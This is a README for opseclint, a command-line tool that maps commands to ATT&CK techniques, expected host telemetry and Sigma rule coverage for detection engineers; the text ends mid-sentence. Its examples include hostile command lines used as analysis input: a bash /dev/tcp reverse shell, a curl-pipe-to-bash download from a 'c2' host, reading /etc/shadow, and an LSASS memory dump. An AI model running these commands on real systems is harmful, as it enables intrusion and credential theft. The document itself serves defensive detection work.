<!-- Back to top anchor -->

<a id="readme-top"></a>

<!-- PROJECT SHIELDS -->
<div align="center"><nobr>

[![Crates.io][crates-shield]][crates-url]<!--
-->[![Downloads][downloads-shield]][downloads-url]<!--
-->[![CI][ci-shield]][ci-url]<!--
-->[![Marketplace][marketplace-shield]][marketplace-url]<!--
-->[![Stargazers][stars-shield]][stars-url]<!--
-->[![Issues][issues-shield]][issues-url]<!--
-->[![MIT License][license-shield]][license-url]

</nobr></div>

<!-- PROJECT HEADER -->
<br />
<div align="center">
  <img src="docs/eye-mark.svg" alt="opseclint" width="88" height="88">
  <h1 align="center">opseclint</h1>

  <p align="center">
    A detection-coverage analyzer for the command line. <em>“what would a defender see?”</em>
    <br />
    <a href="#usage"><strong>Explore the docs »</strong></a>
    <br />
    <br />
    <a href="https://crates.io/crates/opseclint">Install</a>
    &middot;
    <a href="https://github.com/ezekiellabs/opseclint/issues/new?labels=bug&template=bug_report.yml">Report Bug</a>
    &middot;
    <a href="https://github.com/ezekiellabs/opseclint/issues/new?labels=detection-logic&template=coverage_request.yml">Request Coverage</a>
  </p>
</div>

![opseclint demo](docs/demo.svg)

<!-- TABLE OF CONTENTS -->
<details>
  <summary>Table of Contents</summary>
  <ol>
    <li>
      <a href="#about-the-project">About The Project</a>
      <ul>
        <li><a href="#who-its-for">Who it's for</a></li>
        <li><a href="#built-with">Built With</a></li>
      </ul>
    </li>
    <li>
      <a href="#getting-started">Getting Started</a>
      <ul>
        <li><a href="#prerequisites">Prerequisites</a></li>
        <li><a href="#installation">Installation</a></li>
      </ul>
    </li>
    <li>
      <a href="#usage">Usage</a>
      <ul>
        <li><a href="#platforms">Platforms</a></li>
        <li><a href="#real-sigma-rules">Real Sigma rules</a></li>
        <li><a href="#github-code-scanning">GitHub code scanning</a></li>
        <li><a href="#use-as-a-github-action">Use as a GitHub Action</a></li>
        <li><a href="#detectability-score">Detectability score</a></li>
        <li><a href="#how-it-works">How it works</a></li>
        <li><a href="#use-it-as-a-library">Use it as a library</a></li>
        <li><a href="#use-it-from-an-agent">Use it from an agent</a></li>
      </ul>
    </li>
    <li><a href="#whats-shipped">What's shipped</a></li>
    <li><a href="#contributing">Contributing</a></li>
    <li><a href="#license">License</a></li>
    <li><a href="#contact">Contact</a></li>
    <li><a href="#acknowledgments">Acknowledgments</a></li>
  </ol>
</details>

<!-- ABOUT THE PROJECT -->

## About The Project

**opseclint** points at a command, a script, or a post-exploitation playbook and
statically resolves each action to the [MITRE ATT&CK][attack-url] technique(s) it
implements, the host telemetry it emits, and the detections that would fire.
Each with a detectability score. It answers one question: **“what would a
defender see?”** across **Linux/auditd**, **Windows/Sysmon**, and **macOS/Endpoint
Security**.

```console
$ opseclint -c 'bash -i >& /dev/tcp/198.51.100.10/4444 0>&1'

opseclint — detection-coverage report (linux-auditd)
1 line analyzed, 1 finding

  L1  [CRITICAL 82]  Bash /dev/tcp reverse shell — interactive C2 channel
        technique  T1059.004 Command and Scripting Interpreter: Unix Shell
        telemetry  bash execve() followed by connect() to attacker IP
        detection  Sigma: Reverse shell via /dev/tcp redirection (proc_creation_lnx)

summary  loudest action: CRITICAL (82)
```

### Who it's designed for

- **Detection engineers** validating coverage. “If an operator ran this, would
  my ruleset catch it, and with what telemetry?”
- **Purple teams** mapping an engagement's actions to expected detections.
- **Red teams** (under authorization) reasoning about a playbook's telemetry
  footprint.

> [!NOTE]
> opseclint describes **detectability**, or the defensive signal an action
> generates. It is **not** an evasion tool: it does not recommend “quieter”
> alternatives. Absence of a finding means only that nothing in the knowledge
> base matched, and never that an action is stealthy.

### Built With

[![Rust][rust-shield]][rust-url]
[![MITRE ATT&CK][attack-shield]][attack-url]
[![Sigma][sigma-shield]][sigma-url]
[![SARIF][sarif-shield]][sarif-url]

<p align="right">(<a href="#readme-top">back to top</a>)</p>

<!-- GETTING STARTED -->

## Getting Started

### Prerequisites

Nothing at runtime. `opseclint` ships as a single self-contained binary. To build
from source you need a stable [Rust][rust-url] toolchain (edition 2024).

### Installation

```bash
cargo install opseclint          # from crates.io
```

Or grab a prebuilt binary for Linux, macOS (Intel + Apple Silicon), or Windows
from the [Releases][releases-url] page, or build from a checkout:

```bash
cargo build --release            # -> target/release/opseclint
```

**Docker**: a tiny (~750 KB, `scratch`-based) image is published to GHCR:

```bash
docker run --rm -v "$PWD":/work ghcr.io/ezekiellabs/opseclint /work/script.sh
docker run --rm ghcr.io/ezekiellabs/opseclint -c 'curl http://c2/x | bash'
```

<p align="right">(<a href="#readme-top">back to top</a>)</p>

<!-- USAGE -->

## Usage

```bash
opseclint script.sh                 # analyze a file (Linux/auditd by default)
opseclint -c 'sudo cat /etc/shadow' # analyze a single command
cat playbook.sh | opseclint         # read from stdin
opseclint app.ps1 --platform windows-sysmon   # analyze against Windows/Sysmon

opseclint script.sh --min 50        # only show findings >= detectability 50
opseclint script.sh --json          # machine-readable output
opseclint script.sh --sarif         # SARIF 2.1.0 (GitHub code scanning)
opseclint script.sh --navigator     # ATT&CK Navigator layer (JSON)
opseclint script.sh --sigma ./sigma # enrich with a real SigmaHQ checkout
opseclint script.sh --check-rule r.yml    # does this Sigma rule fire on each line?
opseclint --explain r.yml                 # how can this rule fire, and what benign lines does it hit?
opseclint --regression --sigma ./sigma --cases tests/   # regression-test a ruleset against labeled command lines
opseclint --lint ./rules            # Sigma rules that can never fire, duplicate each other, or match almost anything
opseclint script.sh --sigma ./sigma --coverage-gaps   # which actions no rule catches
opseclint script.sh --scaffold       # starter Sigma rule(s) per action (YAML)
opseclint --sigma ./sigma --verify-detections --platform windows   # do the KB's Sigma claims fire?
opseclint --feasibility --sigma ./sigma --audit-rules /etc/audit/rules.d   # which rules can never fire here?
opseclint --feasibility --sigma ./sigma --sysmon-config sysmonconfig.xml  # same, for a Sysmon config
opseclint --feasibility --sigma ./sigma --siem-fields mapping.json --siem-scope windows/process_creation  # same, for what your SIEM indexed
opseclint --feasibility --sigma ./sigma --sysmon-config new.xml --diff base.json --ci  # did this edit take rules dark?
opseclint --feasibility --sigma ./sigma --sysmon-config sysmonconfig.xml --navigator > dark.json  # ATT&CK layer of dead techniques
opseclint script.sh --ci --threshold 70   # exit 1 if loudest action >= 70

opseclint --telemetry events.json --platform windows-sysmon   # ingest real Sysmon telemetry
```

### Ingesting real telemetry

The runs above are _predictive_: given a command, opseclint resolves the
telemetry a sensor **would** emit. `--telemetry` flips the direction — it
ingests the events a sensor **actually recorded** and maps each back to
techniques, detectability, and coverage, answering "given what the sensor did
record, which techniques does this represent?"

Three formats are supported, selected with `--format`:

- `sysmon` (the default) — Windows **Sysmon Event ID 1** (Process Create), as a
  JSON array of events or JSONL. Network, file and registry events (EID 3 / 11 /
  13) are read too.
- `auditd` — Linux **auditd** `execve` events, as raw `audit.log` text. The
  multi-line `SYSCALL` / `EXECVE` / `CWD` records of one event are reassembled by
  their `audit(…)` id, the argv rebuilt from the `EXECVE` fields (quoted and
  hex-encoded values decoded), and the program taken from the `exe` path.
  `SOCKADDR` and `PATH` records supply network and file events.
- `esf` — macOS **Endpoint Security** `NOTIFY_EXEC` events, as `eslogger exec`
  JSON (array, single object, or JSONL). The image, argv, and working directory come from
  `event.exec.target`; the calling process supplies a real `ParentImage`.
  `NOTIFY_OPEN` / `NOTIFY_CREATE` / `NOTIFY_WRITE` / `NOTIFY_CONNECT` supply
  file and network events.

```bash
opseclint --telemetry sysmon-events.json --platform windows-sysmon
opseclint --telemetry audit.log --format auditd --platform linux-auditd
opseclint --telemetry exec.jsonl --format esf --platform macos-es
```

Each record reduces to the same `Command` the analyzer already understands, so
`--json`, `--sarif`, `--navigator`, and `--edr` all work on ingested events, and
observed verdicts agree with the predictive ones. Only process-execution records
are ingested as their own units; other event classes are skipped and counted —
but on **all three formats** a recognized network/file/registry event is
**correlated by process id** back to the execution that caused it and shown as
confirmed secondary telemetry (a green `◉ observed:` line), turning predicted
telemetry into recorded proof.

Pass `--users <passwd-file>` to resolve numeric auditd uids to names (so
`User`-keyed detections resolve); without it, a numeric uid is left unresolved
rather than guessed.

A non-execution event with no captured causing execution (a registry Run-key set
by an uncaptured process, a LaunchAgent plist written by a service) is matched
directly against the KB's `event` axis, producing a standalone finding — so
persistence written outside a captured command still surfaces:

```console
$ opseclint --telemetry audit.log --format auditd --platform linux
● CRITICAL 85  Access to /etc/shadow — password hash exposure   (T1003.008)
               ◉ observed: file opened /etc/shadow
● HIGH     58  Writing to system cron locations — scheduled-task persistence
               ◉ observed: file created /etc/cron.d/backdoor
```

Because a real event carries more than a command line, pairing `--telemetry`
with `--sigma` evaluates each detection against the **recorded event** — so a
rule keyed on a field a command line can't supply resolves instead of reading
`indeterminate`:

```bash
opseclint --telemetry sysmon-events.json --platform windows-sysmon --sigma ./sigma
# ◆ Sigma: Certutil Spawned By An Office Application (…) fires (high)
#   — predictive mode would read: indeterminate (needs ParentImage)
```

See [`docs/design/telemetry-ingest.md`](docs/design/telemetry-ingest.md).

### Platforms

Select the host telemetry model with `--platform` (default `linux-auditd`):

| Platform         | Telemetry model                                  |
| ---------------- | ------------------------------------------------ |
| `linux-auditd`   | Linux with auditd / EDR syscall events           |
| `windows-sysmon` | Windows with Sysmon (Event IDs) / Security log   |
| `macos-es`       | macOS with Endpoint Security (ESF) / unified log |

Each platform has its own embedded knowledge base, so `whoami` resolves to Linux
`execve()` telemetry, a Windows Sysmon EID 1, or a macOS ESF `NOTIFY_EXEC`
depending on the target. Windows program names are normalized
(`C:\…\certutil.exe` → `certutil`). When combined with `--sigma`, rules are
filtered to the platform's `logsource.product`.

### Real Sigma rules

By default, detection references in the seed KB are _representative_. Point
`--sigma` at a checkout of [SigmaHQ/sigma][sigma-url] (or any directory of Sigma
YAML) and opseclint indexes every rule by its ATT&CK technique tag, then replaces
each finding's references with the **genuine rule titles and UUIDs** that match.
Platform-relevant rules only.

```bash
git clone --depth 1 https://github.com/SigmaHQ/sigma
opseclint examples/recon.sh --sigma sigma/rules
# ◆ Sigma: Linux Command History Tampering (fdc88d25-…) fires (high)
# ◆ Sigma: Linux Reverse Shell Indicator (83dcd9f6-…) no-fire (critical)
```

Each attached rule is also **evaluated** against the matched command, so the
line notes whether it would actually `fire`, `no-fire`, or is `indeterminate`
(the rule needs a field a static analyzer can't see). The same parsed index
backs [`--coverage-gaps`](#coverage-gaps---coverage-gaps).

The parsed index is cached to disk (fingerprinted by the ruleset directory), so
repeat runs against a large checkout skip re-parsing and note `[cached]` on a
hit. Override the location with `OPSECLINT_CACHE_DIR`; `--no-sigma-cache`
bypasses it.

### Evaluate a single rule (`--check-rule`)

Beyond technique-tag matching, opseclint can evaluate a command against a Sigma
rule's actual `detection:`/`condition:` logic and report, per command, whether it
**FIRES**, **NO-FIRE**s, or is **INDETERMINATE**. The last meaning the rule keys
on a field a static analyzer can't synthesize (e.g. `ParentImage`, a hash), so
opseclint honestly abstains rather than guess.

```console
$ opseclint script.sh --check-rule docker_socket.yml
sigma rule check: Docker Socket Access Via Curl Or Wget (85f46916-…)
  L1   curl   FIRES
  L2   wget   NO-FIRE
  L7   curl   INDETERMINATE
         (needs ParentImage)
```

### Explain a rule (`--explain`)

Point it at one Sigma rule and it answers the two triage questions: *what would
make this fire?* and *what ordinary activity does it catch?* It rewrites the
rule's `condition` as the distinct ways it can be satisfied, marks each field
by whether a command line carries it or only a host sensor does, and, where it
can, builds an example command line for each way that the evaluator confirms
fires. Then it runs the rule against the knowledge base's modeled attack
commands and against a built-in corpus of ordinary admin and developer
commands (the same corpus the knowledge base is tested against for false
positives).

```console
$ opseclint --explain sigma/rules/windows/process_creation/proc_creation_win_certutil_download.yml
opseclint · explain · Suspicious Download Via Certutil.EXE (19b08b1c-…)
  level medium · status test · logsource windows / process_creation · evaluated as windows-sysmon

CONDITION  all of selection_*

SEARCHES
  selection_flags
      CommandLine contains any of 'urlcache ', 'verifyctl ', 'URL '  [cmdline]
  selection_http
      CommandLine contains 'http'  [cmdline]
  selection_img  (any one of these)
      Image ends with '\certutil.exe'  [partial]
    or
      OriginalFileName is 'CertUtil.exe'  [partial]

TRIGGER SHAPES  1 way to fire
   1. selection_flags + selection_http + selection_img
      e.g. certutil.exe urlcache http
      decidable from a command line

FALSE-POSITIVE SURFACE · built-in benign corpus
  ✓ fires on none of it
  24 evaluated · 0 fire · 24 no-fire · 0 undecided
  rule author expects: Unknown
```

The platform comes from the rule's `logsource.product` (`--platform` is the
fallback). `--benign FILE` adds your own known-benign command lines, which is
the corpus that actually means something: the built-in one is a few dozen
commands and a smoke test, not a false-positive rate. Undecided lines are
counted apart from no-fire ones, because a rule that needs `ParentImage` has
not spared a line it could not decide. With `--ci`, the run exits `1` when the
rule fires on any benign line, so a rule edit can be gated on it; `--json`
gives the whole report.

Against the pinned SigmaHQ ruleset it builds a confirmed example for 1,299 of
the 1,942 ways its 1,462 Linux, macOS and Windows `process_creation` rules can
fire. A way with no example is not proven unreachable: it needs host
telemetry, a regex, or values that do not compose into one command line.

### Regression-test a ruleset (`--regression`)

Detection engineers edit rules constantly, usually with no test suite.
`--regression` is one: each rule gets command lines it must fire on and lines
it must not, kept in small YAML case files keyed by the rule's Sigma `id`, and
the whole ruleset is checked against them on every change. The name follows
SigmaHQ's own regression tests, which replay recorded sample events; these use
command lines instead, so they need no sensor samples.

```yaml
# tests/clear-logs.yml
rule: 80915f59-9b56-4616-9de0-fd0dea6c12fe   # Linux Logs Clearing Attempts
match:
  - "shred -u /var/log/auth.log"
nomatch:
  - "rm -rf target/debug"
```

```console
$ opseclint --regression --sigma sigma/rules --cases tests/
opseclint · regression
────────────────────────────────────────────────────────────
 2686 rules run, 1 with case files
 36955 pass  7 fail  31080 undecided
 1271 rule(s) could not be decided on any line: they key on fields a command line does not carry, so they were not tested

 ✗ File or Folder Permissions Change
   linux/auditd/execve/lnx_auditd_file_or_folder_permissions.yml · 74c01ace-…
   [benign] chmod 644 index.html  should not fire, did
     benign
 …
```

Every Linux, Windows and macOS detection rule under `--sigma` also runs
against the built-in benign corpus (plus `--benign FILE`) and the knowledge
base's attack commands for its platform. Each judged line is PASS, FAIL or
UNDECIDED, and UNDECIDED is never a pass: a rule keyed on `ParentImage` or
`EventID` cannot be settled from a command line, and the summary counts those
rules apart so "0 failures" cannot hide "0 rules tested". A case file naming
a rule the ruleset no longer has is a failure too.

**Start from something.** `--init` writes a starter case file for every rule
that has none, from the example lines `--explain` confirms fire and the
knowledge base's attack commands the rule catches, each marked as generated.
It never overwrites a file. Against the pinned SigmaHQ ruleset it seeds 1,032
of 2,686 rules; the rest need host telemetry or have no line that composes.
Generated lines prove only that a rule fires today: they catch a regression,
not a wrong rule. Add `nomatch:` lines of your own.

```bash
opseclint --regression --sigma sigma/rules --cases tests/ --init
```

**Gate a pull request on it.** `--ci` exits `1` on any failing line or
unusable case file. On a ruleset with known false positives, save a report on
the base branch and gate on change instead: `--baseline` lists lines a rule
stopped firing on (its own `match:` lines and the knowledge base's attack
commands) and benign lines it started firing on, and `--ci` then fails only on
those. The knowledge base's commands mean a rule with no case file still
reports when an edit stops it catching a modeled attack.

```bash
opseclint --regression --sigma base/rules --cases tests/ --json > base.json
opseclint --regression --sigma rules --cases tests/ --baseline base.json --ci
```

Each command on a compound line is evaluated with the whole line as its
`CommandLine`, as everywhere else here, so write one command per case line.

### Lint a ruleset (`--lint`)

`--lint` reads Sigma rules and nothing else, and asks what their logic can
match. It works on the condition rather than the metadata, and compares rules
with each other across the whole ruleset.

```console
$ opseclint --lint tests/fixtures/lint
opseclint · lint
────────────────────────────────────────────────────────────
 2 rules linted
 2 error  0 warning  0 info

 never-fires (2)
   Filter excludes everything it selects
     can never fire: `filter` excludes everything it selects
     broken.yml
   Process rule keyed on a script-block field
     can never fire: it needs `ScriptBlockText`, which windows/process_creation never carries
     broken.yml

 No finding is not proof a rule works. `sigma check` covers metadata and style.
```

| Check | Severity | What it means |
| --- | --- | --- |
| `never-fires` | error | No way the rule can fire is satisfiable: it needs a field its log source never carries, its own filter excludes everything it selects, or one field would need two values at once |
| `unknown-modifier` | error | A modifier the Sigma specification does not define |
| `dead-branch` | warning | As `never-fires`, for one way the rule can fire; the others still work |
| `inert-filter` | warning | An exclusion on a field the log source never carries, so it never excludes anything |
| `broad` | warning | One way to fire requires next to nothing of the record |
| `duplicate` | warning | Another rule on the same log source matches exactly the same records, however it is written |
| `old-syntax` | warning | An aggregation in the condition, or `timeframe`: replaced by correlation rules |
| `revoked-technique` | warning | A tag naming an ATT&CK technique id that has been revoked |
| `no-technique` | info | No ATT&CK technique tag |
| `covered` | info | Another rule, at the same level or higher, already matches everything this one does |

`--ci` exits `1` on errors only. `--lint-skip covered,no-technique` leaves
checks out, and `--json` gives every finding (text shows the first 20 of each).

**Silence is not a clean bill of health.** Each logic finding is a proof over
the rule's patterns, so a regex or an unmodeled modifier is only ever equal to
itself, and the report counts the rules it could not analyze and the log
sources whose fields it does not know. Field lists cover Sysmon's Windows
categories, PowerShell, and Linux and macOS `process_creation`. They say what
*any* known sensor emits; for what yours collects, use
[`--feasibility`](#detection-feasibility---feasibility).

**Run it beside `sigma check`, not instead.** pySigma's validators and
SigmaHQ's cover metadata, naming, tags and field taxonomy far more fully. This
adds what the condition can match. On the pinned SigmaHQ `rules` directory
(3,141 rules, about a second) it finds no errors, one unreachable branch, and
30 rules another rule already covers.

### Coverage gaps (`--coverage-gaps`)

The headline purple-team feature: given a playbook and a real `--sigma` ruleset,
report the **blind spots**, or actions whose ATT&CK techniques _have_ rules, yet
none of those rules actually fire on the specific command.

```console
$ opseclint examples/recon.sh --sigma sigma/rules --coverage-gaps
opseclint — coverage gaps (linux-auditd) vs 251 rule(s)

  ✓ COVERED  L23  Bash /dev/tcp reverse shell   [T1059.004, T1071]
        fires: Suspicious Reverse Shell Command Line
  ⚠ GAP      L18  Socket / network connection discovery   [T1049]
        rule(s) exist for its technique(s), but none fire
  ? INDET    L6   System owner / current user discovery   [T1033]
        needs host fields to confirm

summary  1 gap(s), 10 covered, 3 indeterminate, 2 no-rules
```

`GAP` = a rule for that technique exists but wouldn't trigger on this action;
`INDET` = a matching rule needs a field a static analyzer can't see; `NO-RULES`
= the ruleset has nothing for that technique. With `--ci`, the run exits
non-zero when any gap is found.

### Detection feasibility (`--feasibility`)

The question one layer down from "what would a defender see?": given a ruleset
and the host's actual sensor configuration (auditd or Sysmon), which rules are **dead on arrival**,
because the sensor never produces the records they key on?

```console
$ opseclint --feasibility --sigma sigma/rules --audit-rules /etc/audit/audit.rules
At least 49 of 53 auditd-fed rule(s) can never fire with this config.
  DEAD 49  LIVE 0  UNKNOWN 4

DEAD · provably cannot fire — what the config never produces
    31  no audit rule produces EXECVE records (needs an execve/execveat syscall rule or a -p x watch)
    11  no audit rule produces PATH records
    10  no audit rule produces SYSCALL records
```

That is a stock distribution `audit.rules`, with no rules in it, against the
pinned SigmaHQ ruleset. Each rule gets one of four verdicts:

- `DEAD`: provably cannot fire. Every path through its `condition:` needs a
  record type, syscall, or audit key the config never produces, or one an
  `exclude` / `never` rule drops (cited by file and line).
- `LIVE`: the records it needs are collected without filtering. It *can*
  fire, not that it will.
- `UNKNOWN`: only filtered collection could feed it, such as an `auid`
  filter, a path watch, or a user-space record type.
- `NOT-ANALYZED`: its log source is not something an auditd config describes
  (`process_creation`, `file_event`, …), or it is a correlation or filter rule.

Linux `process_creation` rules are left out by default, because an audit
config cannot say whether your SIEM maps auditd execve events onto that
category. If it does, say so:

```console
$ opseclint --feasibility --sigma sigma/rules --audit-rules audit.rules --process-creation auditd
```

Those rules then need an audited `execve` / `execveat`, and are read through
a fixed mapping (`Image` from `exe`, `CommandLine` from the `EXECVE`
arguments, `CurrentDirectory` from `CWD`, `User` from `uid`/`auid`). On the
stock config above, that adds 122 dead rules. A rule that needs
`ParentImage` or `ParentCommandLine`, which an auditd record does not carry,
reads `UNKNOWN` rather than `DEAD`, since a pipeline such as Laurel can add
them.

`DEAD` is a floor: anything the analysis cannot prove lands in `UNKNOWN`. The
condition is evaluated, not just the field list, so `selection_a or
selection_b` stays live when only one branch is dead, and `not filter` with a
dead filter is always true. auditd's first-match ordering, `-A`, `-D`,
`-a never,task` and `-e 0` are honored. `--json` lists every rule; with `--ci`
the run exits non-zero when any rule is `DEAD`. See the
[design note](docs/design/detection-feasibility.md).

The same question for Windows, against a Sysmon configuration XML:

```console
$ opseclint --feasibility --sigma sigma/rules --sysmon-config sysmonconfig-export.xml
At least 128 of 1864 Sysmon-fed rule(s) can never fire with this config.
  DEAD 128  LIVE 1329  UNKNOWN 407

DEAD · provably cannot fire — what the config never produces
   100  ImageLoad is not logged (empty include filter) (sysmonconfig-export.xml:425)
    23  ProcessAccess is not logged (empty include filter) (sysmonconfig-export.xml:472)
     2  RegistryEvent events it needs are excluded (2 config lines, e.g. sysmonconfig-export.xml:738)
     2  no PipeEvent include rule can match (sysmonconfig-export.xml:853)
     1  DnsQuery events it needs are excluded (sysmonconfig-export.xml:937)
```

That is SwiftOnSecurity's config. A Sigma category maps to the Sysmon event
that feeds it (`file_event` to `FileCreate`, `registry_set` to
`RegistryEvent`, …), and because Sysmon filters on the same fields Sigma rules
key on, the comparison goes down to content: an include-only event type is
`DEAD` for a rule when no include rule can match what the rule searches for,
and `LIVE` when one covers it; an exclude rule kills a rule only when it drops
*everything* the rule searches for. `onmatch` include and exclude (exclude
wins), `RuleGroup` and `Rule` `groupRelation`, and Sysmon's conditions are
modeled; negated conditions (`is not`, `excludes`, …) never prove anything,
and event types the config does not mention read `UNKNOWN`. The report notes
that `process_creation` and `registry_*` can also come from the Security log,
which a Sysmon config does not describe.

#### What did your SIEM actually index? (`--siem-fields`)

No sensor config to hand, or more than one sensor feeding the same index? Give
feasibility the field list the SIEM itself reports, and say which rules it
describes:

```console
$ printf 'Image\nCommandLine\n' > fields.txt
$ opseclint --feasibility --sigma sigma/rules --siem-fields fields.txt --siem-scope windows/process_creation
At least 242 of 1183 in-scope rule(s) can never fire with this field list.
  DEAD 242  LIVE 941  UNKNOWN 0

DEAD · provably cannot fire — a field the list never shows
   173  field `ParentImage` is not in the field list (also tried: process.parent.executable, parent_process_path, parent_process_exec)
```

That is a deliberately thin list against the pinned SigmaHQ ruleset; an
ECS-mapped Sysmon process index (`curl 'localhost:9200/logs-windows.sysmon_operational-*/_mapping'`)
leaves none dead. `--siem-fields` reads an Elasticsearch `_mapping` or `_field_caps` response
(runtime and multi-fields included), a Splunk `| fieldsummary` export as CSV or
JSON, or one field name per line; repeat it to combine lists. `--siem-scope` is
`PRODUCT[/CATEGORY[/SERVICE]]`, comma-separated, one product: rules outside it
are `NOT-ANALYZED`, because a Sysmon index's fields say nothing about
PowerShell rules.

A rule is `DEAD` when every way it can fire needs a field that is not in the
list. That is a claim about the data the list came from; `fieldsummary` covers
search-time extractions over the window you searched. `LIVE` only means the
fields are listed: an Elastic mapping or index template can declare a field no
document has carried. A `null`, empty or
`|exists: false` match needs no field, and a field under a `not` never kills a
rule. Field names compare case-insensitively, whole or by final dotted segment
(`winlog.event_data.Image` carries `Image`), and through built-in ECS and
Splunk CIM names. A field your SIEM renames some other way reads as missing, so
each `DEAD` names the field and every name tried; add yours with
`--siem-field-map map.yml` (`Image: proc_path`, or a list). `--diff`,
`--navigator`, `--json` and `--ci` work as they do for a sensor config.

#### Did this config change take anything dark? (`--feasibility --diff`)

Save a feasibility report with `--json`, edit the config, and diff the new run
against it. Only verdicts that moved are listed, each newly dead rule with the
config line responsible:

```console
$ opseclint --feasibility --sigma sigma/rules --sysmon-config sysmonconfig.xml --json > base.json
$ # ...add <Image condition="end with">\rundll32.exe</Image> to the ProcessCreate excludes...
$ opseclint --feasibility --sigma sigma/rules --sysmon-config sysmonconfig.xml --diff base.json --ci
  DEAD 128 → 129  LIVE 1329 → 1328  UNKNOWN 407 → 407

1 rule(s) can no longer fire that could before.

NEWLY DEAD 1 · this change took them dark
  Suspicious WebDav Client Execution Via Rundll32.EXE (windows/process_creation/…)  LIVE → DEAD
      ProcessCreate events it needs are excluded (sysmonconfig.xml:85)
```

Only one of the 86 process-creation rules that mention rundll32 dies, and
that is the analysis being careful rather than lucky: an exclusion kills a rule
only when it drops *everything* the rule could match. A rule that also accepts
an `OriginalFileName` (a renamed copy), keys on `CommandLine` alone, or watches
rundll32 as the *parent* still has events the exclusion lets through. Rules are
matched by Sigma `id` (by path when an id is missing or shared), so the same
diff works across a ruleset update; rules added to the ruleset that are dead
on arrival are listed too. With `--ci` it exits `1` when any rule is dead now
that was not dead before, which makes it a pull-request check for a sensor
config. A baseline for a different platform or sensor is refused.

#### Which techniques go dark? (`--feasibility --navigator`)

Add `--navigator` to get an [ATT&CK Navigator](https://mitre-attack.github.io/attack-navigator/)
layer instead of the report. Each technique tagged on a checked rule is scored
by the share of its rules *not* proven dead, so `0` (red) means every checked
rule for it can never fire under this config; the comment lists the dead
rules. Against the pinned SigmaHQ ruleset, SwiftOnSecurity's Sysmon config
darkens 3 of 277 techniques outright (`T1027.002`, `T1055.011`, `T1129`, each
through `ImageLoad` or `ProcessAccess` being off), and a stock distribution
`audit.rules` darkens 41 of the 46 techniques its auditd rules cover. A
technique missing from the layer had no rule checked, which is not the same
as covered.

```console
$ opseclint --feasibility --sigma sigma/rules --sysmon-config sysmonconfig.xml --navigator > dark.json
```

#### Across public configs: the Ezekiel Index

`scripts/ezekiel-index.sh` runs `--feasibility --json` for every config in
[`index/sources.json`](index/sources.json) (public Sysmon and auditd baselines,
each pinned to a commit) against a pinned SigmaHQ ruleset, and counts per
ATT&CK technique instead of per rule: how much of ATT&CK has a rule that can
fire on what each config collects. Each result records every input revision,
so `--from index.json` reproduces it exactly. The
[methodology](docs/design/ezekiel-index.md) covers what is counted, why the
result is a range, and what it is not. Published results live in
[`index/results/`](index/results).

```console
$ cargo build --release
$ scripts/ezekiel-index.sh --out index-out     # pinned inputs
$ scripts/ezekiel-index.sh --latest            # upstream HEAD, recorded
```

### Coverage diff (`--diff`)

Save a report with `--json`, then later compare a new run against it to see what
coverage changed — findings **added**, **removed**, or whose detectability / Sigma
verdict **shifted**. It answers "did this change make me louder or quieter?" —
whether the change is to the playbook (did I get stealthier?) or to the `--sigma`
ruleset (did my new rules close gaps?).

```console
$ opseclint before.sh --json > baseline.json
$ opseclint after.sh --diff baseline.json

opseclint · coverage diff · linux-auditd
baseline 4 finding(s) · current 2 finding(s)
────────────────────────────────────────────────────────────
 + MEDIUM   35  Running process discovery  T1057
 - CRITICAL 82  Bash /dev/tcp reverse shell — interactive C2 channel  T1059.004, T1071
 - CRITICAL 80  Piping downloaded content directly into a shell interpreter  T1059.004, T1105
 - HIGH     55  Remote file transfer / HTTP client — tool ingress or exfil  T1105
────────────────────────────────────────────────────────────
 summary  +1 · -3 · ~0 · max noise 82 → 45 · quieter
```

Collapsed per rule (not per line), so it survives line-number shifts. `--diff`
honors `--json` for a machine-readable delta, and pairs with `--sigma` to catch a
rule flipping a finding from `no-fire` to `fires`. With `--ci`, the run exits
non-zero when the change is **louder** — peak detectability rose above the
baseline — matching the tool's "loudest action" metric.

Combine it with **`--coverage-gaps`** to diff blind spots between two rulesets —
which gaps **closed** and which **opened** — the purple-team "did my new rules
actually improve coverage, and did anything regress?" check:

```console
$ opseclint playbook.sh --sigma old-rules --coverage-gaps --json > gaps.json
$ opseclint playbook.sh --sigma new-rules --coverage-gaps --diff gaps.json

opseclint · coverage-gap diff · linux-auditd
gaps 3 → 1 · covered 5 → 7
────────────────────────────────────────────────────────────
 ✓ CLOSED   Bash /dev/tcp reverse shell — interactive C2 channel  GAP → COVERED [T1059.004, T1071]
 ⚠ OPENED   Socket / network connection discovery  COVERED → GAP [T1049]
────────────────────────────────────────────────────────────
 summary  1 closed · 1 opened · 0 changed · coverage regressed
```

Here `--ci` exits non-zero when coverage **regressed** — a previously-covered
action became a blind spot, or the total gap count rose.

### EDR telemetry (`--edr`)

The native telemetry line answers "what does the OS record?"; `--edr` answers the
question "what would my EDR console show?" by mapping each finding to
the concrete sensor event or hunting table the major EDRs surface it as. Pass a
vendor (`crowdstrike`, `defender`, `sentinelone`, `elastic`) or omit the value for
all four. Output is otherwise unchanged, so it stays opt-in.

```console
$ opseclint -c 'rundll32 comsvcs.dll, MiniDump 660 lsass.dmp full' --platform windows --edr

 ● CRITICAL 84  L1  LSASS memory dump via comsvcs.dll MiniDump — credential access
                ├ T1003.001 OS Credential Dumping: LSASS Memory
                ├ ◈ Sysmon EID 10 (Process Access) targeting lsass.exe
                ├ ◆ Sigma: LSASS dump via comsvcs MiniDump (proc_creation_win) (high)
                ├ ◎ CrowdStrike Falcon: (credential-access detection; ProcessRollup2 of the accessing process)
                ├ ◎ Microsoft Defender for Endpoint: DeviceEvents (ActionType OpenProcessApiCall)
                ├ ◎ SentinelOne: Cross-Process (open process handle)
                └ ◎ Elastic Defend: process (event.action:process_access)
```

Mapping works by classifying the native telemetry into an **event class** (process
creation, network connection, file write, module load, LSASS access, log clear, …)
and looking that class up per vendor so new KB entries get EDR coverage for free.
CrowdStrike values are `event_simpleName`, Defender values are Advanced Hunting
tables, SentinelOne values are Deep Visibility event types, and Elastic values are
ECS `event.category`/`event.type`. They're **representative**. Validate against
your own sensor version and telemetry config. A `(…)` value means that sensor has
no first-class event for the class and the activity surfaces indirectly.

### GitHub code scanning

`--sarif` emits [SARIF 2.1.0][sarif-url], so findings surface in a repo's
**Security → Code scanning** tab, tagged with their ATT&CK technique and a
`security-severity` derived from the detectability score. See
[`.github/workflows/ci.yml`](.github/workflows/ci.yml) for an upload job.

### Use as a GitHub Action

A composite action ([`action.yml`](action.yml)) downloads a released binary and
analyzes a path in CI (Linux runners). `@v1` follows the latest 1.x release;
pin a full tag such as `@v1.9.0` and set `version:` to the same tag for a
